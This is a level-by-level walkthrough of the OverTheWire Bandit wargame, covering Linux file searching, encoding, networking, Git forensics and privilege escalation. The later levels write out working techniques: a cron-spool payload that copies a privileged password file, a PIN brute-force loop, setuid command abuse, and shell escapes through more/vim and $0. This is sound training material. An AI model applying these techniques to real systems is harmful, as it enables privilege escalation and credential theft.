# OverTheWire: Bandit Complete Writeups (Levels 0–33)

> **Responsible Disclosure Note:** In accordance with OverTheWire guidelines, no live level passwords or private keys are included in this document. These notes focus strictly on methodology, command-line execution, troubleshooting, and underlying Linux security concepts.

---

## Table of Contents

- [Setup & General Rules](#setup--general-rules)
- [Part 1: File Reading, Searching & Text Filtering (Levels 0–9)](#part-1-file-reading-searching--text-filtering-levels-09)
- [Part 2: Encoding, Ciphers & Nested Compression (Levels 10–12)](#part-2-encoding-ciphers--nested-compression-levels-1012)
- [Part 3: SSH Keys, Raw Sockets, TLS & Port Scanning (Levels 13–17)](#part-3-ssh-keys-raw-sockets-tls--port-scanning-levels-1317)
- [Part 4: Shell Restrictions, Setuid Binaries & Cron Jobs (Levels 18–24)](#part-4-shell-restrictions-setuid-binaries--cron-jobs-levels-1824)
- [Part 5: Pager Shell Escapes & Setuid Chaining (Levels 25–26)](#part-5-pager-shell-escapes--setuid-chaining-levels-2526)
- [Part 6: Git Forensics, Branches, Tags & Hooks (Levels 27–31)](#part-6-git-forensics-branches-tags--hooks-levels-2731)
- [Part 7: Restricted Uppercase Shell Escape (Levels 32–33)](#part-7-restricted-uppercase-shell-escape-levels-3233)
- [Quick Command Cheat Sheet](#quick-command-cheat-sheet)

---

## Setup & General Rules

* **Connection Pattern:** `ssh banditN@bandit.labs.overthewire.org -p 2220` (the port is always `2220`).
* **Localhost Restrictions:** Connections from the server to itself (`localhost`) are blocked for normal SSH logins from one bandit account to another in later levels. Where a level asks you to connect to `localhost` on a special service port, that is a separate, allowed case.
* **Read-Only Home Directories:** Home directories are often read-only in later levels. Use `mktemp -d` for a scratch folder when needed.
* **Silent Passwords:** Passwords do not echo while typing. That is normal.
* **Progression:** Each level password is the SSH login password for the next numbered user (`banditN+1`).

---

## Part 1: File Reading, Searching & Text Filtering (Levels 0–9)

### Level 0 to 1: Reading a file named `readme`

* **Goal:** Log in with the given starting password and read the password stored in a file.
* **Key Idea:** The password sits in a plain file called `readme` in the home directory.
* **Steps:**
  1. Log in as `bandit0`.
  2. List the home directory.
  3. Print the file.
* **Commands:**
  ```bash
  ssh bandit0@bandit.labs.overthewire.org -p 2220
  ls
  cat readme
  ```
* **Problems and Fixes:** None; this is the warm-up level.
* **Takeaway:** Most levels start with simply looking around with `ls` and `cat`.

---

### Level 1 to 2: A filename that is a single dash

* **Goal:** Read the password from a file literally named `-`.
* **Key Idea:** `cat -` is normally interpreted as "read from standard input," so a bare `cat -` hangs instead of opening the file. You must tell the shell this dash is a filename, not an option.
* **Steps:**
  1. List the home directory and see the file named `-`.
  2. Reference it with a relative path so it is not read as an option.
* **Commands:**
  ```bash
  ls -la
  cat ./-
  ```
* **Problems and Fixes:** Running `cat -` alone waits forever for keyboard input; use `./-` or `cat -- -` instead.
* **Takeaway:** Prefixing a filename with `./` (or using `--`) stops the shell or program from treating it as an option flag.

---

### Level 2 to 3: A filename containing spaces

* **Goal:** Read the password from a file called `spaces in this filename`.
* **Key Idea:** Unquoted spaces split a command into multiple arguments, so the filename must be quoted or escaped.
* **Steps:**
  1. List the directory to see the exact name.
  2. Quote the full name when running `cat`.
* **Commands:**
  ```bash
  ls -la
  cat "spaces in this filename"
  ```
* **Problems and Fixes:** Typing the name without quotes makes the shell treat each word as a separate file and fail with `No such file or directory`.
* **Takeaway:** Always quote filenames that contain spaces or special characters.

---

### Level 3 to 4: A hidden dotfile inside a directory

* **Goal:** Find a hidden file inside the `inhere` directory and read it.
* **Key Idea:** Files starting with a dot (`.`) are hidden from a plain `ls` and only appear with the `-a` flag.
* **Steps:**
  1. Move into `inhere`.
  2. List all files including hidden ones.
  3. Print the hidden file.
* **Commands:**
  ```bash
  cd inhere
  ls -la
  cat .Hiding-From-You
  ```
* **Problems and Fixes:** Plain `ls` shows nothing because the file starts with a dot.
* **Takeaway:** Add `-a` to `ls` whenever a directory looks emptier than expected.

---

### Level 4 to 5: Finding the one human-readable file

* **Goal:** One of many files in `inhere` is human-readable ASCII text; the rest are not. Find and read it.
* **Key Idea:** The `file` command reports the type of each file via magic bytes, so you can filter for ASCII text instead of opening every file by hand.
* **Steps:**
  1. Move into `inhere`.
  2. Run `file` on every entry.
  3. Print the one reported as ASCII text.
* **Commands:**
  ```bash
  cd inhere
  file ./*
  cat ./-file07
  ```
* **Problems and Fixes:** Opening every file manually is slow and binary files can clutter the terminal; `file` tells you which one is plain text before you open it.
* **Takeaway:** `file` identifies a file's real type regardless of its name or extension.

---

### Level 5 to 6: Finding a file by size, permission and type

* **Goal:** Somewhere under a maze of directories is a specific file: human-readable, 1033 bytes, non-executable.
* **Key Idea:** `find` can filter by file type, exact byte size, and permission bits all in one command.
* **Steps:**
  1. Search from the maze root with the right filters.
  2. Print the single match.
* **Commands:**
  ```bash
  find . -type f -size 1033c ! -perm /111
  cat <matched_path>
  ```
* **Problems and Fixes:** Searching by hand through dozens of nested folders is impractical; combine `find` flags instead of guessing.
* **Takeaway:** `find` with `-size`, `-type`, and `-perm` can narrow thousands of files down to one in a single pass.

---

### Level 6 to 7: Finding a file system-wide by owner and group

* **Goal:** The file this time is somewhere on the entire filesystem, owned by a given user and group, and a specific size.
* **Key Idea:** `find` can search from `/` across the whole system, and `2>/dev/null` hides the inevitable `Permission denied` noise.
* **Steps:**
  1. Search root (`/`) for the owner, group, and size while discarding stderr errors.
  2. Print the result.
* **Commands:**
  ```bash
  find / -user bandit7 -group bandit6 -size 33c 2>/dev/null
  cat <matched_path>
  ```
* **Problems and Fixes:** Without `2>/dev/null`, the output is swamped with `Permission denied` lines from directories you cannot read.
* **Takeaway:** Redirecting stderr away from stdout keeps search output readable on a shared filesystem.

---

### Level 7 to 8: Searching text with `grep`

* **Goal:** A large file `data.txt` contains many lines; find the password next to the word `millionth`.
* **Key Idea:** `grep` filters a file down to lines matching a pattern, which is far faster than scrolling through thousands of lines by hand.
* **Steps:**
  1. Search the file for the keyword.
* **Commands:**
  ```bash
  grep "millionth" data.txt
  ```
* **Problems and Fixes:** Opening the whole file with `cat` or `more` is slow and makes it easy to scroll past the line you need.
* **Takeaway:** `grep` is the fastest way to find a known word in a large text file.

---

### Level 8 to 9: Finding the one unique line

* **Goal:** `data.txt` holds many duplicated lines and exactly one that appears only once; that line has the password.
* **Key Idea:** `sort` groups identical lines together, and `uniq -u` then prints only the lines with no duplicates.
* **Steps:**
  1. Sort the file, then pipe to `uniq -u` to filter for unique lines.
* **Commands:**
  ```bash
  sort data.txt | uniq -u
  ```
* **Problems and Fixes:** `uniq` only removes *adjacent* duplicates, so the file must be sorted first or it will not work correctly.
* **Takeaway:** `sort | uniq -u` is the standard pipeline for finding the one odd line out in a list.

---

### Level 9 to 10: Extracting printable strings from binary data

* **Goal:** `data.txt` is mostly binary garbage, but it contains some human-readable text preceded by several `=` characters.
* **Key Idea:** The `strings` command pulls out printable text runs from a binary file, and `grep` then narrows it to the line with the marker.
* **Steps:**
  1. Run `strings` on the file and `grep` for the pattern of equals signs.
* **Commands:**
  ```bash
  strings data.txt | grep "=="
  ```
* **Problems and Fixes:** Opening the raw file with `cat` prints unreadable binary noise to the terminal.
* **Takeaway:** `strings` is the essential tool for pulling readable text out of non-text or binary files.

---

## Part 2: Encoding, Ciphers & Nested Compression (Levels 10–12)

### Level 10 to 11: Base64 decoding

* **Goal:** `data.txt` contains Base64-encoded data.
* **Key Idea:** `base64 -d` reverses the encoding back to the original text.
* **Steps:**
  1. Decode the file.
* **Commands:**
  ```bash
  base64 -d data.txt
  ```
* **Problems and Fixes:** None; a direct one-liner.
* **Takeaway:** Base64 is a common, reversible text-safe encoding—not encryption.

---

### Level 11 to 12: ROT13 decoding

* **Goal:** The text in `data.txt` is scrambled with a ROT13 substitution cipher.
* **Key Idea:** `tr` can perform a ROT13 substitution by mapping each letter to the one 13 places later in the alphabet.
* **Steps:**
  1. Pipe the file through a ROT13 character translation.
* **Commands:**
  ```bash
  cat data.txt | tr 'A-Za-z' 'N-ZA-Mn-za-m'
  ```
* **Problems and Fixes:** Confusing ROT13 with Base64; they are different, unrelated transformations often chained together.
* **Takeaway:** `tr` can implement simple letter-substitution ciphers like ROT13 directly from the command line.

---

### Level 12 to 13: Repeated decompression

* **Goal:** `data.txt` is a hexdump of data that has been compressed multiple times with different tools.
* **Key Idea:** Reversing a hexdump gives real binary data, and then `file` reveals each compression format one layer at a time (`gzip`, `bzip2`, `tar`, etc.).
* **Steps:**
  1. Copy the file to a scratch directory.
  2. Reverse the hexdump into real binary using `xxd -r`.
  3. Repeatedly check the file type and decompress until a readable ASCII text file remains.
* **Commands:**
  ```bash
  mkdir /tmp/work12 && cp data.txt /tmp/work12 && cd /tmp/work12
  xxd -r data.txt > data2
  file data2

  # Repeat: rename with the appropriate extension, then use the matching tool:
  mv data2 data2.gz && gunzip data2.gz
  mv data2 data2.bz2 && bunzip2 data2.bz2
  tar -xf data2
  # After each step, run `file` on the new output and repeat
  ```
* **Problems and Fixes:**
  * Skipping the `file` check at each step wastes time guessing the wrong decompressor; always check the file type before choosing a tool.
  * Working directly in the home directory can get messy or fail due to permissions; use a `/tmp` scratch folder.
* **Takeaway:** Nested archives are unwrapped one layer at a time, checking the magic-byte type after every step.

---

## Part 3: SSH Keys, Raw Sockets, TLS & Port Scanning (Levels 13–17)

### Level 13 to 14: SSH login with a supplied private key

* **Goal:** A private SSH key in the home directory logs in directly as `bandit14` without a password.
* **Key Idea:** `ssh -i` points `ssh` at a specific private key file instead of asking for a password.
* **Steps:**
  1. Use the key to connect to `bandit14`.
  2. Read `/etc/bandit_pass/bandit14` once logged in.
* **Commands:**
  ```bash
  ssh -i sshkey.private bandit14@bandit.labs.overthewire.org -p 2220
  cat /etc/bandit_pass/bandit14
  ```
* **Problems and Fixes:** Overly permissive file permissions on a private key cause `ssh` to refuse it (`UNPROTECTED PRIVATE KEY FILE`); run `chmod 600` on the key if that happens.
* **Takeaway:** Key-based authentication is common in later Bandit levels and real-world infrastructure, not just passwords.

---

### Level 14 to 15: Submitting a password over a plain TCP port

* **Goal:** Port `30000` on `localhost` expects the current password and returns the next one.
* **Key Idea:** `nc` (Netcat) opens a raw TCP connection so you can send text directly to a listening service.
* **Steps:**
  1. Connect to the port and pipe in the current password.
* **Commands:**
  ```bash
  cat /etc/bandit_pass/bandit14 | nc localhost 30000
  ```
* **Problems and Fixes:** Forgetting to pipe or type the password in results in an empty or hanging connection.
* **Takeaway:** `nc` is a simple, versatile way to interact with any raw TCP service by hand.

---

### Level 15 to 16: Submitting a password over TLS

* **Goal:** Port `30001` expects the same thing as the previous level, but wrapped in TLS/SSL.
* **Key Idea:** `openssl s_client` connects to the port with an SSL/TLS handshake the same way a browser connects to an HTTPS site.
* **Steps:**
  1. Connect with `openssl s_client`, paste the current password, and press Enter.
* **Commands:**
  ```bash
  openssl s_client -connect localhost:30001 -quiet
  # After it connects, paste the current password and press Enter
  ```
* **Problems and Fixes:** Plain `nc` fails here because the service speaks TLS rather than unencrypted text.
* **Takeaway:** `openssl s_client` is a handy manual TLS client for testing and interacting with encrypted services.

---

### Level 16 to 17: Port scanning plus a TLS service

* **Goal:** Somewhere in the range `31000` to `32000` is a service that, when given the current password over SSL, returns an SSH private key.
* **Key Idea:** `nmap` finds which ports are open and running SSL services; then `openssl s_client` talks to the right one.
* **Steps:**
  1. Scan the port range for open ports and service versions.
  2. Connect to each SSL candidate and submit the current password.
  3. Save the returned RSA private key locally, restrict permissions to `600`, and log in as `bandit17`.
* **Commands:**
  ```bash
  nmap -sV -p 31000-32000 localhost

  # For each open port that offers SSL/TLS:
  openssl s_client -connect localhost:<port> -quiet
  # Paste the current password; one port returns a private RSA key

  # Save it in a scratch directory, restrict permissions, and connect:
  chmod 600 /tmp/key.priv
  ssh -i /tmp/key.priv bandit17@bandit.labs.overthewire.org -p 2220
  ```
* **Problems and Fixes:**
  * Several ports can be open, including echo services, so test each SSL-enabled port until one returns the key.
  * The returned key must be saved cleanly, including `-----BEGIN RSA PRIVATE KEY-----` and `-----END RSA PRIVATE KEY-----` lines, with `600` permissions.
* **Takeaway:** Combining a port scanner (`nmap`) with a manual protocol client (`openssl s_client`) narrows down which service actually matters.

---

### Level 17 to 18: Diffing two files

* **Goal:** Two almost-identical files, `passwords.old` and `passwords.new`, differ by exactly one line: the new password.
* **Key Idea:** `diff` shows only the lines that differ between two files instead of requiring a manual line-by-line comparison.
* **Steps:**
  1. Run `diff` on the two files.
* **Commands:**
  ```bash
  diff passwords.old passwords.new
  ```
* **Problems and Fixes:** Comparing by eye is error-prone when the files are long; `diff` makes the single changed line immediately obvious.
* **Takeaway:** `diff` is the standard tool for spotting what changed between two versions of a file.

---

## Part 4: Shell Restrictions, Setuid Binaries & Cron Jobs (Levels 18–24)

### Level 18 to 19: A login shell that logs you out immediately

* **Goal:** Logging in as `bandit18` immediately disconnects because `.bashrc` contains an `exit` command before you can type anything.
* **Key Idea:** `ssh` can execute a single remote command without starting an interactive shell, bypassing the interactive `.bashrc` startup script that kicks you out.
* **Steps:**
  1. Pass `cat readme` directly as an argument to the `ssh` command.
* **Commands:**
  ```bash
  ssh bandit18@bandit.labs.overthewire.org -p 2220 "cat readme"
  ```
* **Problems and Fixes:** A normal interactive `ssh` login reads `.bashrc` first and disconnects before you can enter any commands.
* **Takeaway:** `ssh user@host <command>` executes one command non-interactively and skips interactive shell startup files.

---

### Level 19 to 20: A setuid binary that runs any command as the next user

* **Goal:** A setuid binary `bandit20-do` in the home directory runs whatever command you give it as `bandit20`.
* **Key Idea:** A setuid binary executes with its file owner's privileges (`bandit20`), regardless of who invokes it.
* **Steps:**
  1. Run the binary with `cat /etc/bandit_pass/bandit20` as its arguments.
* **Commands:**
  ```bash
  ./bandit20-do cat /etc/bandit_pass/bandit20
  ```
* **Problems and Fixes:** Running the binary with no arguments just prints its usage message.
* **Takeaway:** Misconfigured setuid wrappers allow arbitrary command execution as the binary's owner (a pattern reused in Level 26).

---

### Level 20 to 21: A setuid binary that connects back to you

* **Goal:** This level's setuid binary, `suconnect`, connects out to a port on `localhost` and compares what it receives to the current password (`bandit20`).
* **Key Idea:** You start a listener with `nc` first, then trigger the setuid program, which connects to your listener and—once fed the current password—sends back the next one.
* **Steps:**
  1. Start a listener on a chosen port in one terminal (or backgrounded) ready to send the `bandit20` password.
  2. In a second terminal, run `suconnect` pointed at that port.
* **Commands:**
  ```bash
  # Terminal A (listener serving the current bandit20 password)
  echo "<bandit20_password>" | nc -lvp <port>

  # Terminal B (trigger the setuid binary to connect back)
  ./suconnect <port>
  ```
* **Problems and Fixes:**
  * Requires two shells or a backgrounded process (`&`) since `nc` must be listening before `suconnect` attempts to connect.
  * Picking a port already in use causes `nc` to fail to bind; choose an unused high port (e.g., `4444` or `12345`).
* **Takeaway:** A setuid program is still exploitable if it trusts unauthenticated input arriving over a local network socket.

---

### Level 21 to 22: Reading a cron job

* **Goal:** A cron job runs periodically as `bandit22` and writes the next password somewhere on disk.
* **Key Idea:** Scheduled system jobs are listed in `/etc/cron.d/`, and reading the script they invoke reveals exactly what it does and where it writes output.
* **Steps:**
  1. List `/etc/cron.d/`.
  2. Read the cron entry for `bandit22`, find the script path it calls, and read that script.
  3. Read the output file written by the script.
* **Commands:**
  ```bash
  ls /etc/cron.d/
  cat /etc/cron.d/cronjob_bandit22
  cat /usr/bin/cronjob_bandit22.sh
  cat /tmp/<output_file_from_script>
  ```
* **Problems and Fixes:** World-readable `/tmp` files written by privileged cron jobs expose sensitive data to any local user.
* **Takeaway:** Auditing `/etc/cron.d/` and referenced scripts is a core privilege-escalation enumeration step on Linux.

---

### Level 22 to 23: A cron job with a computed, non-obvious filename

* **Goal:** This time the cron script writes the password to a file in `/tmp` whose name is computed with `md5sum` from the username, making it look unpredictable at first glance.
* **Key Idea:** Reading the script shows the exact formula used to generate the filename, allowing you to compute it yourself for `bandit23`.
* **Steps:**
  1. Find and read the cron script for `bandit23`.
  2. Reproduce its MD5 hash calculation substituting `bandit23` for `$(whoami)`.
  3. Read the resulting `/tmp/<hash>` file.
* **Commands:**
  ```bash
  cat /etc/cron.d/cronjob_bandit23
  cat /usr/bin/cronjob_bandit23.sh

  # Replicate the script's hash calculation for user bandit23:
  echo "I am user bandit23" | md5sum | cut -d ' ' -f 1
  cat /tmp/<computed_md5_hash>
  ```
* **Problems and Fixes:** Running `$(whoami)` directly evaluates to `bandit22` instead of `bandit23`, producing the wrong hash.
* **Takeaway:** Security through an obscure or hashed filename fails immediately once an attacker can read the generation logic.

---

### Level 23 to 24: Injecting a payload into a cron job

* **Goal:** The cron job for this level runs, as `bandit24`, any script it finds in a spool directory writable by `bandit23`, and then deletes it.
* **Key Idea:** You can drop your own executable shell script into that spool directory; since cron executes it as `bandit24`, your script can copy `/etc/bandit_pass/bandit24` to a readable location.
* **Steps:**
  1. Read the cron entry and script to see which directory it scans and what ownership/permission rules it enforces.
  2. Create a scratch folder and a script that copies the password file to a world-readable output file.
  3. Make both the directory and script accessible (`chmod 777`), copy the script into the spool directory, and wait ~60 seconds for cron to execute it.
* **Commands:**
  ```bash
  cat /etc/cron.d/cronjob_bandit24
  cat /usr/bin/cronjob_bandit24.sh

  mkdir -p /tmp/myfix && chmod 777 /tmp/myfix && cd /tmp/myfix
  cat > payload.sh << 'SCRIPT'
  #!/bin/bash
  cat /etc/bandit_pass/bandit24 > /tmp/myfix/out.txt
  chmod 666 /tmp/myfix/out.txt
  SCRIPT

  chmod 777 payload.sh
  cp payload.sh /var/spool/bandit24/foo/

  # Wait ~1 minute for cron to execute and clean up the spool file, then:
  cat /tmp/myfix/out.txt
  ```
* **Problems and Fixes:**
  * Both the scratch folder and payload script need wide-open permissions (`777`) because the cron job runs as `bandit24` while you are `bandit23`.
  * Files inside the spool directory are deleted right after execution, so the payload must write its output to your scratch directory.
* **Takeaway:** A world-writable spool directory executed automatically by a higher-privileged user is a classic Linux privilege-escalation vulnerability.

---

### Level 24 to 25: Brute forcing a 4-digit PIN

* **Goal:** A service on port `30002` accepts the current password plus a 4-digit PIN (`0000` to `9999`) and returns the next password only for the correct PIN.
* **Key Idea:** Since the service does not rate-limit or lock out attempts, a loop can generate all 10,000 combinations and stream them over a single TCP connection.
* **Steps:**
  1. Generate a file containing `<bandit24_password> 0000` through `9999`.
  2. Pipe all 10,000 lines into `nc localhost 30002` in one batch and filter out the failure messages.
* **Commands:**
  ```bash
  mkdir -p /tmp/work24 && cd /tmp/work24
  for i in $(seq -w 0 9999); do
      echo "<bandit24_password> $i"
  done > all_pins.txt

  nc localhost 30002 < all_pins.txt | grep -v "Wrong!"
  ```
* **Problems and Fixes:**
  * Opening 10,000 separate `nc` connections is slow and noisy; streaming all guesses over a single persistent TCP connection finishes in seconds.
  * Filtering out `"Wrong!"` with `grep -v` immediately reveals the successful response without needing to guess the exact success wording.
* **Takeaway:** Without rate limiting or account lockout, a 4-digit PIN ($10^4$ keyspace) can be brute-forced in seconds.

---

## Part 5: Pager Shell Escapes & Setuid Chaining (Levels 25–26)

### Level 25 to 26: Escaping a non-bash login shell

* **Goal:** Log in to `bandit26` using the private key found in `bandit25`'s home directory. `bandit26` does not use `/bin/bash`.
* **Key Idea:** The login shell of `bandit26` is `/usr/bin/showtext`, a script that runs `more ~/text.txt` and then exits. `more` only pauses for user input when the file is taller than the terminal window. If it pauses, pressing `v` launches `vim`, from which you can spawn a bash shell.
* **Steps:**
  1. Inspect `/etc/passwd` and `/usr/bin/showtext` while logged in as `bandit25`.
  2. Copy `bandit26.sshkey` to your local machine with `scp` and set `chmod 600`.
  3. Shrink your terminal height to 3 or 4 rows (resize the window or run `stty rows 3`) before connecting.
  4. Connect with the key; the output pauses at `--More--`.
  5. Press `v` to open `vim`, set the shell to `/bin/bash`, and spawn it.
* **Commands:**
  ```bash
  # On bandit25: inspect the restricted shell
  grep bandit26 /etc/passwd
  cat /usr/bin/showtext

  # On your local machine:
  scp -P 2220 bandit25@bandit.labs.overthewire.org:bandit26.sshkey .
  chmod 600 bandit26.sshkey
  stty rows 3
  ssh -i bandit26.sshkey bandit26@bandit.labs.overthewire.org -p 2220

  # At the --More-- prompt, press 'v' to enter vim, then run:
  :set shell=/bin/bash
  :shell
  ```
* **Problems and Fixes:**
  * If `--More--` does not appear and the session closes immediately, your terminal window was too tall and displayed the entire banner at once. Make the window shorter before connecting.
  * Attempting `ssh ... localhost` from inside `bandit25` fails due to the localhost SSH restriction; connect from your own machine instead.
* **Takeaway:** A restricted login shell is only as strong as the binaries it launches—any pager or editor with a shell-out feature (`more`, `less`, `vim`) can break containment.

---

### Level 26 to 27: Using a setuid binary after a shell escape

* **Goal:** From the `bandit26` bash shell you obtained, retrieve the password for `bandit27`.
* **Key Idea:** The home directory of `bandit26` contains `bandit27-do`, a setuid binary owned by `bandit27`.
* **Steps:**
  1. Repeat the `vim` escape from Level 25 to get an interactive bash shell as `bandit26`.
  2. List the home directory to confirm `bandit27-do` is present.
  3. Execute `bandit27-do` with `cat /etc/bandit_pass/bandit27`.
* **Commands:**
  ```bash
  ls -la
  ./bandit27-do cat /etc/bandit_pass/bandit27
  ```
* **Problems and Fixes:** Once you log in directly as `bandit27`, its home directory is empty—that is expected for the upcoming Git-focused levels.
* **Takeaway:** Chaining a restricted-shell escape with a local setuid binary completes vertical privilege escalation between users.

---

## Part 6: Git Forensics, Branches, Tags & Hooks (Levels 27–31)

### Level 27 to 28: Cloning a Git repository over SSH

* **Goal:** Clone `bandit27-git/repo` from your own machine and read the password.
* **Key Idea:** Git can use SSH over a custom port (`2220`) as its transport. The SSH password for `bandit27-git` is the same as `bandit27`'s password.
* **Steps:**
  1. Create a clean working directory on your local machine.
  2. Clone the repository using the `ssh://` URL on port `2220`.
  3. Read `README`.
* **Commands:**
  ```bash
  mkdir -p ~/bandit27 && cd ~/bandit27
  git clone ssh://bandit27-git@bandit.labs.overthewire.org:2220/home/bandit27-git/repo
  cd repo
  ls -la
  cat README
  ```
* **Problems and Fixes:** Cloning from inside the Bandit SSH session fails due to the localhost restriction; clone from your own machine.
* **Takeaway:** Always inspect the working tree of a newly cloned repository first.

---

### Level 28 to 29: Secrets in Git history

* **Goal:** Clone `bandit28-git/repo` and recover the password.
* **Key Idea:** The current `README.md` shows a redacted password (`xxxxxxxx`), but Git preserves full commit history. A secret removed in a later commit remains visible in earlier commits.
* **Steps:**
  1. Clone the repository and inspect `README.md`.
  2. View the commit log with `git log --oneline`.
  3. Inspect the commit prior to the `"fix info leak"` commit using `git show`.
* **Commands:**
  ```bash
  mkdir -p ~/bandit28 && cd ~/bandit28
  git clone ssh://bandit28-git@bandit.labs.overthewire.org:2220/home/bandit28-git/repo
  cd repo
  git log --oneline
  git show <commit_hash_before_fix>
  ```
* **Problems and Fixes:** Checking out the very first initial commit shows an empty `README.md` before the password was added; inspect the middle commit (`add missing data`) or view the diff of `fix info leak`.
* **Takeaway:** Deleting a credential in a new commit does not remove it from a Git repository—exposed secrets must always be rotated and purged from history.

---

### Level 29 to 30: Hidden data on another branch

* **Goal:** Clone `bandit29-git/repo` and find the password.
* **Key Idea:** The `README.md` on `master` states that no passwords are stored in production, but repositories often contain unmerged development branches.
* **Steps:**
  1. Clone the repository.
  2. List all local and remote branches with `git branch -a`.
  3. Check out the `dev` branch and read `README.md`.
* **Commands:**
  ```bash
  mkdir -p ~/bandit29 && cd ~/bandit29
  git clone ssh://bandit29-git@bandit.labs.overthewire.org:2220/home/bandit29-git/repo
  cd repo
  git branch -a
  git checkout dev
  cat README.md
  ```
* **Problems and Fixes:** Ensure you create a fresh folder per level so you do not accidentally run `git checkout` inside an earlier level's repo.
* **Takeaway:** A Git repository is more than its default branch—always enumerate all remote branches (`git branch -a` or `git log --all --oneline`).

---

### Level 30 to 31: Git tags

* **Goal:** Clone `bandit30-git/repo` and find the password.
* **Key Idea:** The working directory and commit log appear empty of secrets, and there is only one branch. Git tags are independent references that do not appear in standard `git branch` output.
* **Steps:**
  1. Clone the repository.
  2. List all tags with `git tag`.
  3. Display the contents of the `secret` tag with `git show`.
* **Commands:**
  ```bash
  mkdir -p ~/bandit30 && cd ~/bandit30
  git clone ssh://bandit30-git@bandit.labs.overthewire.org:2220/home/bandit30-git/repo
  cd repo
  git tag
  git show secret
  ```
* **Problems and Fixes:** If standard commands show nothing, `git show-ref` lists every reference (heads, tags, remotes) in the repository.
* **Takeaway:** Git stores objects across commits, branches, tags, and stashes—check all reference namespaces during repository audits.

---

### Level 31 to 32: Pushing to a remote and `.gitignore`

* **Goal:** Push a file named `key.txt` containing `May I come in?` to the remote `master` branch.
* **Key Idea:** The repository includes a `.gitignore` rule matching `*.txt`, causing a normal `git add` to skip `key.txt`. Force-adding overrides `.gitignore`, and a server-side Git hook prints the next password during `git push`.
* **Steps:**
  1. Clone the repository and read `README.md` and `.gitignore`.
  2. Create `key.txt` with the exact required string.
  3. Force-add (`git add -f`), commit, and push to `origin master`.
  4. Read the `remote:` lines returned in the push output.
* **Commands:**
  ```bash
  mkdir -p ~/bandit31 && cd ~/bandit31
  git clone ssh://bandit31-git@bandit.labs.overthewire.org:2220/home/bandit31-git/repo
  cd repo
  cat .gitignore
  echo "May I come in?" > key.txt
  git add -f key.txt
  git commit -m "Add key.txt"
  git push origin master
  ```
* **Problems and Fixes:**
  * If Git reports `Author identity unknown`, configure local repo identity first with `git config user.name "user"` and `git config user.email "user@example.com"`.
  * Verify `key.txt` contains the exact string `May I come in?` without extra typos.
* **Takeaway:** `.gitignore` only prevents accidental tracking (easily bypassed with `git add -f`), and server-side hooks can execute logic and return output on push.

---

## Part 7: Restricted Uppercase Shell Escape (Levels 32–33)

### Level 32 to 33: The uppercase shell

* **Goal:** Escape from a restricted login shell (`uppershell`) that converts all user input to uppercase before execution.
* **Key Idea:** Standard commands like `ls` or `cat` become `LS` and `CAT` and fail. However, positional shell variables composed solely of symbols and digits are unaffected by uppercasing—`$0` expands to the path of the running shell (`/bin/sh`), spawning an unrestricted shell.
* **Steps:**
  1. Log in as `bandit32` and wait for the `>>` prompt.
  2. Type `$0` and press Enter.
  3. Once the standard `$` prompt appears, verify your user and read `/etc/bandit_pass/bandit33`.
* **Commands:**
  ```bash
  ssh bandit32@bandit.labs.overthewire.org -p 2220
  >> $0
  $ whoami
  $ cat /etc/bandit_pass/bandit33
  ```
* **Problems and Fixes:**
  * Typing `0` without `$` fails with `Permission denied`; `$0` is required for positional parameter expansion.
  * Typing `exit` in the uppercase shell becomes `EXIT` and fails; press `Ctrl+D` to send EOF and disconnect cleanly.
* **Takeaway:** Input sanitization filters fail when shell variable expansion occurs *after* character transformation.

---

## Quick Command Cheat Sheet

### File & Text Hunting (Levels 0–9)

```bash
ls -la                                           # Show hidden dotfiles too
cat ./-                                          # Read a file literally named "-"
cat "name with spaces"                           # Quote filenames containing spaces
file ./*                                         # Identify actual file types via magic bytes
find . -type f -size 1033c ! -perm /111          # Find by type, byte size, and non-executable bits
find / -user U -group G -size Nc 2>/dev/null     # System-wide search suppressing stderr noise
grep "pattern" file                              # Search text for a pattern
sort file | uniq -u                              # Find the single non-duplicated line
strings file | grep "=="                         # Pull printable strings from binary data
```

### Encoding & Compression (Levels 10–12)

```bash
base64 -d file                                   # Decode Base64
tr 'A-Za-z' 'N-ZA-Mn-za-m' < file                # Decode ROT13
xxd -r file > out                                # Reverse a hexdump to binary
gunzip / bunzip2 / tar -xf                       # Unwrap nested archive layers
```

### Networking & TLS (Levels 14–16, 20, 24)

```bash
nc host port                                     # Connect to a raw TCP port
nc -lvp port                                     # Listen on a local TCP port
openssl s_client -connect host:port -quiet       # Connect to an SSL/TLS service
nmap -sV -p LOW-HIGH host                        # Scan a specific port range
```

### Privilege & Scheduling (Levels 19, 21–23, 26)

```bash
./setuid-binary cat /etc/bandit_pass/banditN     # Execute command via setuid wrapper
cat /etc/cron.d/cronjob_banditN                  # Inspect scheduled cron definitions
```

### Git Forensics & Pushing (Levels 27–31)

```bash
git log --oneline                                # History of current branch
git log --all --oneline                          # History across all branches
git show <hash>                                  # Inspect changes in a specific commit
git branch -a                                    # List local and remote branches
git tag                                          # List repository tags
git show <tag>                                   # Inspect tag contents
git show-ref                                     # List all Git references
git add -f <file>                                # Force-add a file ignored by .gitignore
git commit -m "msg" && git push origin master    # Commit and push changes to remote
```

### Shell Escapes (Levels 25, 32)

```bash
# Inside vim (triggered from more/less via 'v'):
:set shell=/bin/bash
:shell

# Inside the uppercase-enforcing shell:
$0                                               # Spawns an unrestricted /bin/sh session
```
